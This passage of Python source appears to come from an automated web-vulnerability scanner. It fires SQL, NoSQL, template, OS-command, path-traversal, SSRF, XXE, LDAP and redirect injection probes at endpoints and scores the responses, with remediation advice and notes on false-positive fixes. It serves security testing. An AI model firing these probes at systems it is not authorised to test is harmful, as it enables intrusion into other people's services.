        m_url_t, m_body_t, m_hdr_t = _apply_param(
            method, url, body, headers.get("Content-Type", ""), headers,
            param, true_p,
        )
        m_url_f, m_body_f, m_hdr_f = _apply_param(
            method, url, body, headers.get("Content-Type", ""), headers,
            param, false_p,
        )
        r_t = self._send(method, m_url_t, m_body_t, m_hdr_t)
        r_f = self._send(method, m_url_f, m_body_f, m_hdr_f)
        res.requests_sent += 2
        if r_t is not None and r_f is not None:
            d_true = self._diff(baseline, r_t)
            d_false = self._diff(baseline, r_f)
            # True should be close to baseline; False should be very different
            if (d_true["body_similarity"] > 0.85 and
                    d_false["body_similarity"] < 0.65 and
                    r_t.status_code == baseline.status and
                    r_f.status_code != baseline.status):
                res.findings.append(InjectionFinding(
                    module="injection_sqli_boolean",
                    title=f"SQL Injection (boolean-based) on `{param.name}`",
                    severity="high",
                    evidence=(f"TRUE payload `{true_p}` returned response "
                              f"similar to baseline (sim="
                              f"{d_true['body_similarity']:.2f}); "
                              f"FALSE payload `{false_p}` returned a "
                              f"significantly different response (sim="
                              f"{d_false['body_similarity']:.2f}, status "
                              f"{baseline.status}→{r_f.status_code}). This "
                              f"differential strongly implies SQL evaluation."),
                    remediation=("Parameterised queries. Reject input that "
                                 "contains quotes or SQL operators at the "
                                 "application boundary."),
                    confidence="probable", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r_f.status_code, cvss_score=8.6,
                ))
                return

        # Time-based: inject SLEEP/WAITFOR; if payload adds ~3s, SQL ran
        for payload in SQLI_TIME_PAYLOADS(self.config.time_based_delay_sec)[:2]:
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""), headers,
                param, payload,
            )
            r, elapsed = self._send_and_time(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            baseline_sec = baseline.timing_ms / 1000
            if elapsed - baseline_sec >= (self.config.time_based_delay_sec - 0.5):
                # Re-run to confirm — kill network-jitter false positives
                r2, elapsed2 = self._send_and_time(method, m_url, m_body, m_hdr)
                res.requests_sent += 1
                if elapsed2 - baseline_sec >= (self.config.time_based_delay_sec - 0.5):
                    res.findings.append(InjectionFinding(
                        module="injection_sqli_time",
                        title=f"SQL Injection (time-based blind) on `{param.name}`",
                        severity="high",
                        evidence=(f"Payload `{payload[:50]}` on param "
                                  f"`{param.name}` ({param.location}) produced "
                                  f"response time {elapsed:.2f}s / "
                                  f"{elapsed2:.2f}s vs baseline {baseline_sec:.2f}s "
                                  f"— ~{self.config.time_based_delay_sec}s delay "
                                  f"evidences SQL execution of SLEEP/WAITFOR. "
                                  f"Confirmed with 2 identical payload runs."),
                        remediation=("Parameterised queries. ORM bindings. "
                                     "Never concatenate input into SQL."),
                        confidence="confirmed", param=param.name,
                        param_location=param.location, http_method=method,
                        baseline_status=baseline.status,
                        payload_status=r.status_code, cvss_score=8.6,
                    ))
                    return

    # ── Test: NoSQL injection ─────
    def _test_nosqli(self, method, url, body, headers, param, baseline, res):
        # Only applies when the body is JSON — operator injection is
        # pointless on form-encoded or query-string.
        if param.location != "json":
            return
        for op in NOSQLI_OPERATOR_PAYLOADS[: self.config.max_payloads_per_param]:
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, json.dumps(op),  # passed as raw string
            )
            # Operator injection needs the actual dict, not stringified.
            # Re-apply with the raw dict:
            import copy
            m_body = copy.deepcopy(body)
            try:
                m_body = _set_json_path(m_body, param.name, op)
            except Exception:
                continue
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            d = self._diff(baseline, r)
            # Successful NoSQLi: TRUE-equivalent op returns MORE data than
            # baseline (e.g. $ne: "" matches everyone)
            if (r.status_code == baseline.status and
                    r.status_code < 400 and
                    d["length_ratio"] > 1.5 and
                    d["body_similarity"] < 0.9):
                res.findings.append(InjectionFinding(
                    module="injection_nosqli",
                    title=f"NoSQL Injection (operator-based) on `{param.name}`",
                    severity="high",
                    evidence=(f"Operator payload `{op}` on `{param.name}` "
                              f"returned a response {d['length_ratio']:.1f}× "
                              f"larger than baseline (baseline {baseline.length}B "
                              f"→ payload {d['payload_length']}B). This is "
                              f"consistent with MongoDB-style operator "
                              f"evaluation bypassing the intended equality check."),
                    remediation=("Validate input is a scalar before passing "
                                 "to the DB layer. Reject objects where "
                                 "strings are expected."),
                    confidence="probable", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code, cvss_score=7.4,
                ))
                return

    # ── Test: Reflected XSS ─────
    def _test_xss(self, method, url, body, headers, param, baseline, res):
        for tpl in XSS_PAYLOADS_TPL[: self.config.max_payloads_per_param]:
            marker = _signed_marker("BHxss")
            payload = tpl.format(m=marker)
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            body_text = r.text or ""
            # Marker MUST appear raw (unencoded) — if it's HTML-entity encoded,
            # that's good, not a vuln.
            if marker in body_text:
                # Also check it's inside script-y context
                hit_idx = body_text.find(marker)
                window = body_text[max(0, hit_idx - 40): hit_idx + 40]
                html_encoded = any(
                    enc in body_text for enc in
                    (f"&lt;script&gt;var _bh_={marker}",
                     f"&quot;{marker}&quot;")
                )
                if not html_encoded:
                    confidence = "confirmed" if any(
                        c in window.lower() for c in
                        ("<script", "onerror", "onload", "<svg", "<img", "<iframe")
                    ) else "probable"
                    res.findings.append(InjectionFinding(
                        module="injection_xss_reflected",
                        title=f"Reflected XSS on `{param.name}`",
                        severity="high",
                        evidence=(f"Payload `{payload[:60]}` on `{param.name}` "
                                  f"({param.location}) was reflected UNENCODED "
                                  f"in the response. Signed marker `{marker}` "
                                  f"found at offset {hit_idx} with context: "
                                  f"`...{window[:80]}...`"),
                        remediation=("HTML-encode user input on output. Use a "
                                     "templating engine that escapes by default. "
                                     "Set a strong Content-Security-Policy."),
                        confidence=confidence, param=param.name,
                        param_location=param.location, http_method=method,
                        baseline_status=baseline.status,
                        payload_status=r.status_code, cvss_score=7.4,
                    ))
                    return

    # ── Test: SSTI — hardened against job_2740 false-positive class ───
    #
    # Pre-fix behavior (caused 4 false positives in job_2740):
    #     if "49" in response AND payload not in response:
    #         retest with "${8}" → if "8" in response → CONFIRMED
    # Failure mode: an endpoint returning the SAME response to every
    # payload (byte-identical 200/186 on /api/user) trivially contained
    # both "49" and "8" in its static JSON — so the detector fired on
    # all 4 non-sensitive params despite zero server-side evaluation.
    #
    # Post-fix logic (all 5 signals must hold, else → no finding):
    #   S1  Math payload response must DIFFER from baseline fingerprint
    #       (status + length + body-sha1). Static-response endpoints fail
    #       S1 and get an `ssti_no_signal_body_unchanged` observation.
    #   S2  Math payload response must contain the expected math result
    #       (49 for 7×7, 81 for 9×9).
    #   S3  Literal payload string must NOT appear in the response
    #       (would indicate echo, not evaluation).
    #   S4  Confirmation math payload (9×9 → 81) must produce a response
    #       that ALSO differs from baseline AND from the first math
    #       payload's response. Two different math expressions producing
    #       byte-identical responses proves the server is NOT evaluating.
    #   S5  Confirmation response must contain "81" and not echo the
    #       literal confirmation payload.
    #
    # Also: confidence downgraded to "high" (scanner-strength); the
    # validation_status stays "unverified" — only a human can mark
    # "confirmed" after manual payload replay.
    def _test_ssti(self, method, url, body, headers, param, baseline, res):
        # Fingerprint the baseline for byte-identity comparisons below.
        _base_fp = (baseline.status, baseline.length, baseline.body_hash)
        for p in SSTI_PAYLOADS[: self.config.max_payloads_per_param]:
            # ── S1-S3: first math probe (${7*7} expects "49") ─────────
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, p,
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            fp_7 = self._response_fingerprint(r)
            body_text = r.text or ""
            # S1: response must differ from baseline
            if fp_7 == _base_fp:
                self._emit("ssti_no_signal_body_unchanged", {
                    "method": method, "url": url, "param_name": param.name,
                    "payload_class": "math_7x7",
                    "reason": ("response is byte-identical to baseline — "
                               "endpoint does not process this parameter. "
                               "No SSTI signal."),
                })
                continue
            # S2: expected math result present
            if "49" not in body_text:
                continue
            # S3: payload not echoed literally
            if p in body_text:
                self._emit("ssti_payload_echoed_not_evaluated", {
                    "method": method, "url": url, "param_name": param.name,
                    "payload_class": "math_7x7",
                    "reason": ("literal payload appears in response — this "
                               "is echo/reflection, not server-side "
                               "template evaluation. Not SSTI."),
                })
                continue

            # ── S4-S5: DIFFERENT math confirmation (${9*9} expects 81) ─
            # Use a different expression (not just 7*7 → 8) so that a
            # static-response endpoint cannot accidentally confirm.
            confirm_payload = p.replace("7*7", "9*9")
            m_url2, m_body2, m_hdr2 = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, confirm_payload,
            )
            r2 = self._send(method, m_url2, m_body2, m_hdr2)
            res.requests_sent += 1
            if r2 is None:
                continue
            fp_9 = self._response_fingerprint(r2)
            body2 = r2.text or ""
            # S4a: confirm response differs from baseline
            if fp_9 == _base_fp:
                self._emit("ssti_confirm_body_unchanged", {
                    "method": method, "url": url, "param_name": param.name,
                    "reason": ("confirmation payload response = baseline — "
                               "no SSTI (original signal was spurious)."),
                })
                continue
            # S4b: confirm response differs from first math response
            # (two different math expressions must produce two different
            # responses if the server actually evaluates them).
            if fp_9 == fp_7:
                self._emit("ssti_confirm_identical_to_first_math", {
                    "method": method, "url": url, "param_name": param.name,
                    "reason": ("7*7 and 9*9 payloads produced byte-"
                               "identical responses — server returns the "
                               "same response regardless of math payload. "
                               "Not evaluation. False-positive suppressed."),
                })
                continue
            # S5: expected result present AND no echo
            if "81" not in body2:
                continue
            if confirm_payload in body2:
                continue

            # All 5 signals held — scanner-confidence HIGH, verification
            # still UNVERIFIED (only operator can mark confirmed).
            self._add_finding_if_new(res, InjectionFinding(
                module="injection_ssti",
                title=f"Possible Server-Side Template Injection on `{param.name}`",
                severity="high",
                evidence=(
                    f"Two independent math payloads evaluated server-side:\n"
                    f"  • `{p}` produced response containing `49` "
                    f"(status={fp_7[0]}, length={fp_7[1]}, body-sha1="
                    f"{fp_7[2]}); differs from baseline "
                    f"(status={_base_fp[0]}, length={_base_fp[1]}, body-sha1="
                    f"{_base_fp[2]}); payload literal not echoed.\n"
                    f"  • `{confirm_payload}` produced response containing "
                    f"`81` (status={fp_9[0]}, length={fp_9[1]}, body-sha1="
                    f"{fp_9[2]}); differs from BOTH baseline and first "
                    f"math response; payload literal not echoed.\n"
                    f"NOTE: scanner evidence only — needs manual replay "
                    f"(e.g. `{{{{7*7}}}}` or `${{7*7}}` via authenticated "
                    f"browser session) to confirm evaluation vs. coincidence."
                ),
                remediation=("Never pass unsanitized input into a "
                             "template rendering function. Use a "
                             "safe template method that disables "
                             "expression evaluation."),
                confidence="high", param=param.name,
                param_location=param.location, http_method=method,
                baseline_status=baseline.status,
                payload_status=r.status_code, cvss_score=9.6,
            ))
            return

    # ── Test: Command injection ─────
    def _test_cmdi(self, method, url, body, headers, param, baseline, res):
        # Echo-based first — if marker appears in response, confirmed
        for tpl in CMDI_ECHO_PAYLOADS_TPL[:3]:
            marker = _signed_marker("BHcmdi")
            payload = tpl.format(m=marker)
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, f"{param.original_value}{payload}",
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is not None and marker in (r.text or ""):
                res.findings.append(InjectionFinding(
                    module="injection_cmdi_echo",
                    title=f"OS Command Injection (echo-based) on `{param.name}`",
                    severity="critical",
                    evidence=(f"Payload `{payload}` appended to `{param.name}`'s "
                              f"original value produced the signed marker "
                              f"`{marker}` in the response body. The shell "
                              f"evaluated the `echo` command."),
                    remediation=("Do NOT pass user input to shell commands. "
                                 "Use subprocess with argument arrays and no "
                                 "shell=True. Validate against strict allowlist."),
                    confidence="confirmed", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code, cvss_score=9.8,
                ))
                return

        # Time-based: sleep-N; confirm with 2 runs
        for tpl in CMDI_TIME_PAYLOADS_TPL[:2]:
            payload = tpl.format(s=self.config.time_based_delay_sec)
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, f"{param.original_value}{payload}",
            )
            _, el1 = self._send_and_time(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            baseline_sec = baseline.timing_ms / 1000
            if el1 - baseline_sec >= (self.config.time_based_delay_sec - 0.5):
                _, el2 = self._send_and_time(method, m_url, m_body, m_hdr)
                res.requests_sent += 1
                if el2 - baseline_sec >= (self.config.time_based_delay_sec - 0.5):
                    res.findings.append(InjectionFinding(
                        module="injection_cmdi_time",
                        title=f"OS Command Injection (time-based) on `{param.name}`",
                        severity="critical",
                        evidence=(f"Payload `{payload}` produced response times "
                                  f"{el1:.2f}s / {el2:.2f}s vs baseline "
                                  f"{baseline_sec:.2f}s — ~{self.config.time_based_delay_sec}s "
                                  f"sleep was executed by the shell. Confirmed "
                                  f"with 2 runs."),
                        remediation=("Do NOT pass user input to shell. Use "
                                     "argument arrays via subprocess. If a "
                                     "shell is unavoidable, allowlist strict "
                                     "input patterns."),
                        confidence="confirmed", param=param.name,
                        param_location=param.location, http_method=method,
                        baseline_status=baseline.status,
                        payload_status=0, cvss_score=9.8,
                    ))
                    return

    # ── Test: Path traversal ─────
    def _test_path_traversal(self, method, url, body, headers, param, baseline, res):
        for payload in PATH_TRAVERSAL_PAYLOADS[: self.config.max_payloads_per_param]:
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            body_text = (r.text or "")[:4000]
            # Look for /etc/hostname signature OR /proc/self/status "Name:" line
            if ("Name:" in body_text and
                    re.search(r"^Name:\s+\S+$", body_text, re.MULTILINE)):
                res.findings.append(InjectionFinding(
                    module="injection_path_traversal",
                    title=f"Path Traversal → Local File Disclosure on `{param.name}`",
                    severity="high",
                    evidence=(f"Payload `{payload}` on `{param.name}` returned "
                              f"a response containing a `/proc/self/status`-"
                              f"style `Name:` line — the server resolved the "
                              f"traversal and read a local file."),
                    remediation=("Canonicalise paths; reject `..` sequences; "
                                 "use file-descriptor-based APIs with chroot/"
                                 "jail; never expose filesystem to user "
                                 "input."),
                    confidence="confirmed", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code, cvss_score=8.6,
                ))
                return

    # ── Test: SSRF — hardened against job_2740 single-outlier case ────
    #
    # Pre-fix behavior (caused 1 false positive in job_2740):
    #     Send ONE payload; if elapsed > baseline*3 AND > 1.0s → finding
    # Failure mode: 4 payload samples at 346-426 ms, 5th at 8246 ms.
    # Single timing outlier (20% of samples) tripped the signal despite
    # no change in response size/content and no evidence of outbound
    # fetch. The 8 s spike was network jitter / server GC pause / DB
    # connection stall — all common unrelated causes.
    #
    # Post-fix logic — require statistically meaningful, repeatable
    # timing distinction:
    #   1. Take N=5 samples with a SAFE CONTROL value (not the payload)
    #      → median_ctrl, stddev_ctrl
    #   2. Take N=5 samples with the SSRF payload
    #      → median_payload
    #   3. ALL of these must hold for a finding:
    #      (a) median_payload > max(baseline_sec, median_ctrl) × 3
    #      (b) median_payload > 1.0 s
    #      (c) ≥ 3 of 5 payload samples > median_ctrl × 2 (reproducible)
    #      (d) median_payload − median_ctrl > 3 × stddev_ctrl
    #          (statistically distinct from normal variance)
    #   4. If only an outlier (1-2 slow samples, rest normal) →
    #      emit `ssrf_timing_outlier_not_reproducible` observation
    #      (NOT a finding).
    #
    # Description accuracy: quote the ACTUAL payload scheme (file://,
    # http://127.0.0.1, etc.) instead of the pre-fix string "Loopback
    # port 1" which didn't match the real payloads.
    def _test_ssrf(self, method, url, body, headers, param, baseline, res):
        import statistics as _stats
        N_SAMPLES = 5
        for tpl in SSRF_SAFE_PAYLOADS[: self.config.max_payloads_per_param]:
            marker = _signed_marker("BHssrf")
            payload = tpl.format(m=marker)
            # Derive the scheme for accurate finding text
            try:
                payload_scheme = payload.split("://", 1)[0] if "://" in payload else "(no-scheme)"
            except Exception:
                payload_scheme = "(unknown)"

            # ── Collect control samples (safe value, no SSRF semantics) ─
            ctrl_value = "bh_ssrf_ctrl_" + marker[:8]
            c_url, c_body, c_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, ctrl_value,
            )
            ctrl_samples = []
            for _ in range(N_SAMPLES):
                _, elapsed_ctrl = self._send_and_time(method, c_url, c_body, c_hdr)
                res.requests_sent += 1
                if elapsed_ctrl > 0:
                    ctrl_samples.append(elapsed_ctrl)
            if len(ctrl_samples) < 3:
                # Not enough valid control samples — cannot judge payload.
                continue
            median_ctrl = _stats.median(ctrl_samples)
            stddev_ctrl = _stats.pstdev(ctrl_samples) if len(ctrl_samples) > 1 else 0.0

            # ── Collect payload samples ────────────────────────────────
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            payload_samples = []
            for _ in range(N_SAMPLES):
                _, elapsed_p = self._send_and_time(method, m_url, m_body, m_hdr)
                res.requests_sent += 1
                if elapsed_p > 0:
                    payload_samples.append(elapsed_p)
            if len(payload_samples) < 3:
                continue
            median_payload = _stats.median(payload_samples)

            baseline_sec = baseline.timing_ms / 1000
            # Reproducibility: fraction of samples > 2× median_ctrl
            threshold_repeat = median_ctrl * 2
            above_threshold = sum(1 for s in payload_samples
                                    if s > threshold_repeat)
            statistical_delta = median_payload - median_ctrl

            # Four independent conditions — ALL must hold
            cond_a = median_payload > max(baseline_sec, median_ctrl) * 3
            cond_b = median_payload > 1.0
            cond_c = above_threshold >= 3   # ≥ 60% of samples slow
            cond_d = (statistical_delta >
                       3 * max(stddev_ctrl, 0.05))  # 50ms floor on stddev

            if not (cond_a and cond_b and cond_c and cond_d):
                # Not a finding. Separately observe timing outliers so
                # operators can still see unusual timing in the dashboard.
                if any(s > median_ctrl * 3 for s in payload_samples):
                    self._emit("ssrf_timing_outlier_not_reproducible", {
                        "method": method, "url": url,
                        "param_name": param.name,
                        "payload_scheme": payload_scheme,
                        "control_samples_ms": [int(s * 1000) for s in ctrl_samples],
                        "payload_samples_ms": [int(s * 1000) for s in payload_samples],
                        "median_control_ms": int(median_ctrl * 1000),
                        "median_payload_ms": int(median_payload * 1000),
                        "samples_above_2x_ctrl": above_threshold,
                        "reason": (
                            f"Isolated slow sample(s) but not reproducible "
                            f"across {N_SAMPLES} attempts. median_payload="
                            f"{median_payload*1000:.0f}ms median_control="
                            f"{median_ctrl*1000:.0f}ms. Insufficient "
                            f"evidence for SSRF finding — likely network "
                            f"jitter, GC pause, or server load."),
                    })
                continue

            # All conditions held — repeatable, statistically distinct
            # timing delta. Still scanner-level evidence, needs operator
            # verification via a controlled test.
            self._add_finding_if_new(res, InjectionFinding(
                module="injection_ssrf",
                title=(f"Possible SSRF (repeatable timing delta on "
                        f"`{payload_scheme}` payload) on `{param.name}`"),
                severity="high",
                evidence=(
                    f"Statistically significant timing distinction between "
                    f"safe-control and SSRF-payload samples:\n"
                    f"  payload scheme : {payload_scheme}://\n"
                    f"  payload (sanitized) : {payload[:120]}\n"
                    f"  control  samples (ms) : "
                    f"{[int(s*1000) for s in ctrl_samples]}  "
                    f"median={median_ctrl*1000:.0f}ms "
                    f"stddev={stddev_ctrl*1000:.0f}ms\n"
                    f"  payload  samples (ms) : "
                    f"{[int(s*1000) for s in payload_samples]}  "
                    f"median={median_payload*1000:.0f}ms\n"
                    f"  samples > 2× median_control : {above_threshold}/"
                    f"{len(payload_samples)}\n"
                    f"  statistical delta : "
                    f"{statistical_delta*1000:.0f}ms "
                    f"(> 3× control stddev of {stddev_ctrl*1000:.0f}ms)\n"
                    f"NOTE: timing delta only — no observed outbound "
                    f"request and no response-body change. Manual replay "
                    f"required to confirm server actually fetches the URL."
                ),
                remediation=("Validate URLs server-side: allowlist schemes "
                             "(https only); block private ranges "
                             "(10/8, 172.16/12, 192.168/16, 127/8, "
                             "169.254/16); disable `file://`, `gopher://`, "
                             "`dict://`; never follow redirects."),
                confidence="medium", param=param.name,
                param_location=param.location, http_method=method,
                baseline_status=baseline.status,
                payload_status=0, cvss_score=8.6,
            ))
            return

    # ── Test: XXE ─────
    def _test_xxe(self, method, url, body, headers, param, baseline, res):
        # XXE only applies to XML content-types
        ct = headers.get("Content-Type", "").lower()
        if "xml" not in ct and (not isinstance(body, str) or
                                   "<?xml" not in (body or "")):
            return
        marker = _signed_marker("BHxxe")
        payload = XXE_SAFE_PAYLOADS[0].format(m=marker)
        r = self._send(method, url, payload, headers)
        res.requests_sent += 1
        if r is not None and marker in (r.text or ""):
            res.findings.append(InjectionFinding(
                module="injection_xxe",
                title=f"XML External Entity Expansion (safe marker reflected)",
                severity="high",
                evidence=(f"XXE payload with signed marker `{marker}` was "
                          f"reflected in the response, proving the parser "
                          f"expanded the entity reference. No external "
                          f"resource was requested."),
                remediation=("Disable DTD processing and external entities "
                             "in XML parsers. For libxml2 use "
                             "LIBXML_NONET. For Java use "
                             "XMLConstants.FEATURE_SECURE_PROCESSING."),
                confidence="confirmed", param="xml_body",
                param_location="body", http_method=method,
                baseline_status=baseline.status, payload_status=r.status_code,
                cvss_score=8.6,
            ))

    # ── Test: LDAP ─────
    def _test_ldap(self, method, url, body, headers, param, baseline, res):
        for payload in LDAP_PAYLOADS[: self.config.max_payloads_per_param]:
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            r = self._send(method, m_url, m_body, m_hdr)
            res.requests_sent += 1
            if r is None:
                continue
            body_lo = (r.text or "")[:4000].lower()
            if any(s in body_lo for s in
                   ("ldap_search", "ldap: operations error",
                    "invalid dn syntax", "bad search filter")):
                res.findings.append(InjectionFinding(
                    module="injection_ldap",
                    title=f"LDAP Injection on `{param.name}`",
                    severity="high",
                    evidence=(f"Payload `{payload}` triggered an LDAP error "
                              f"signature in response body — the server passed "
                              f"the input to an LDAP filter without escaping."),
                    remediation=("Escape LDAP metacharacters: ( ) \\ * NUL. "
                                 "Use parameterised LDAP SDK where available."),
                    confidence="confirmed", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code, cvss_score=7.4,
                ))
                return

    # ── Test: Open redirect ─────
    def _test_open_redirect(self, method, url, body, headers, param, baseline, res):
        for tpl in OPEN_REDIRECT_PAYLOADS[: self.config.max_payloads_per_param]:
            marker = _signed_marker("BHor")
            payload = tpl.format(m=marker)
            m_url, m_body, m_hdr = _apply_param(
                method, url, body, headers.get("Content-Type", ""),
                headers, param, payload,
            )
            kw = {"timeout": self.config.per_request_timeout_sec,
                  "allow_redirects": False, "headers": m_hdr}
            if m_body is not None:
                if isinstance(m_body, (dict, list)):
                    kw["json"] = m_body
                else:
                    kw["data"] = m_body
            try:
                r = self.sess.request(method, m_url, **kw)
            except Exception:
                continue
            res.requests_sent += 1
            loc = r.headers.get("Location", "")
            if 300 <= r.status_code < 400 and "example.com" in loc.lower():
                res.findings.append(InjectionFinding(
                    module="injection_open_redirect",
                    title=f"Open Redirect on `{param.name}`",
                    severity="medium",
                    evidence=(f"Payload `{payload}` caused HTTP {r.status_code} "
                              f"redirect to `{loc[:120]}`. The server redirected "
                              f"to an attacker-controlled URL based solely on "
                              f"user input."),
                    remediation=("Validate redirect targets against an "
                                 "allowlist of known-safe domains. Never echo "
                                 "user-controlled URLs into Location headers."),
                    confidence="confirmed", param=param.name,
                    param_location=param.location, http_method=method,
                    baseline_status=baseline.status,
                    payload_status=r.status_code, cvss_score=4.7,
                ))
                return

    # ── Diff helper ─────
    def _diff(self, baseline: Baseline, r: requests.Response) -> dict:
        body = (r.text or "")[:8192]
        return {
            "status_match": r.status_code == baseline.status,
            "length_ratio": (len(r.content or b"") /
                              max(baseline.length, 1)),
            "payload_length": len(r.content or b""),
            "body_similarity": _similarity(baseline.body_sample, body),
            "payload_status": r.status_code,
        }


def _similarity(a: str, b: str) -> float:
    """Jaccard similarity on 3-grams of two strings. Fast and robust to
    small changes."""
    if not a and not b:
        return 1.0
    if not a or not b:
        return 0.0
    def ngrams(s: str) -> set:
        return {s[i:i+3] for i in range(len(s) - 2)}
    A, B = ngrams(a), ngrams(b)
    if not A and not B:
        return 1.0
    inter = len(A & B)
    union = len(A | B) or 1
    return inter / union


# ─── Convenience: test multiple endpoints ──────────────────────────────

def run_injection_scan(
    endpoints: list[dict],
    *,
    auth_headers: Optional[dict] = None,
    auth_role: str = "",
    config: Optional[InjectionConfig] = None,
    event_emitter=None,
) -> dict:
    """Run the injection suite across a list of discovered endpoints.

    `endpoints` is a list of dicts matching browser.CapturedRequest-ish
    shape: {method, url, body, content_type}.

    Phase C — `event_emitter` is a callable `(kind, data)` invoked for
    every attack-execution sub-event. Must not raise. Pass None to
    disable instrumentation.
    """
    cfg = config or InjectionConfig()
    tester = InjectionTester(auth_headers=auth_headers, auth_role=auth_role,
                              config=cfg, event_emitter=event_emitter)
    all_findings: list[dict] = []
    per_endpoint: list[dict] = []
    started = time.time()

    for ep in endpoints[:200]:  # hard cap to avoid runaway scans
        if time.time() - started > cfg.total_timeout_sec:
            break
        try:
            result = tester.test_endpoint(
                method=ep.get("method", "GET"),
                url=ep.get("url") or ep.get("example_url"),
                body=ep.get("body") or ep.get("sample_request_body"),
                content_type=ep.get("content_type") or ep.get(
                    "sample_response_content_type", ""),
            )
            per_endpoint.append({
                "method": ep.get("method", "GET"),
                "url": ep.get("url") or ep.get("example_url"),
                "findings": len(result.findings),
                "tests_run": result.tests_run,
                "requests_sent": result.requests_sent,
                "errors": result.errors,
            })
            all_findings.extend(
                f.as_probe_finding() for f in result.findings
            )
        except Exception as e:
            per_endpoint.append({
                "method": ep.get("method", "GET"),
                "url": ep.get("url") or ep.get("example_url"),
                "error": f"{type(e).__name__}: {e}",
            })

    # Honest totals — summed across all tested endpoints so the backend's
    # accounting dict in web.py gets the correct requests_sent (prevents
    # false "zero work" claim when the scanner DID fire payloads). The
    # previous shape omitted these top-level keys, so web.py's
    # `inj_result.get("requests_sent", 0)` always returned 0.
    _total_requests_sent = sum(
        int(e.get("requests_sent", 0) or 0) for e in per_endpoint)
    _total_tests_run = sum(
        int(e.get("tests_run", 0) or 0) for e in per_endpoint)
    return {
        "duration_sec": round(time.time() - started, 2),
        "endpoints_tested": len(per_endpoint),
        "findings_total": len(all_findings),
        "findings": all_findings,
        "per_endpoint": per_endpoint[:50],
        "auth_used": bool(auth_headers),
        "auth_role": auth_role,
        "requests_sent": _total_requests_sent,
        "tests_run":     _total_tests_run,
    }


SPEC_STATUS = {
    "module": "injections",
    "phase": "L",
    "features_implemented": [
        "sqli_error", "sqli_boolean", "sqli_time",
        "nosqli_operator", "xss_reflected",
        "ssti_math_echo", "cmdi_echo", "cmdi_time",
        "path_traversal_safe_marker", "ssrf_loopback_timing",
        "xxe_safe_marker", "ldap_error", "open_redirect",
        "baseline_comparison", "signed_random_markers",
        "rate_limiting", "auth_header_carry", "parameter_mutation",
        "response_jaccard_similarity",
    ],
    "features_missing": [
        "stored_xss_persistence", "dom_xss_via_browser",
        "out_of_band_callbacks", "blind_sqli_dns",
        "second_order_injection", "waf_bypass_variants",
    ],
}
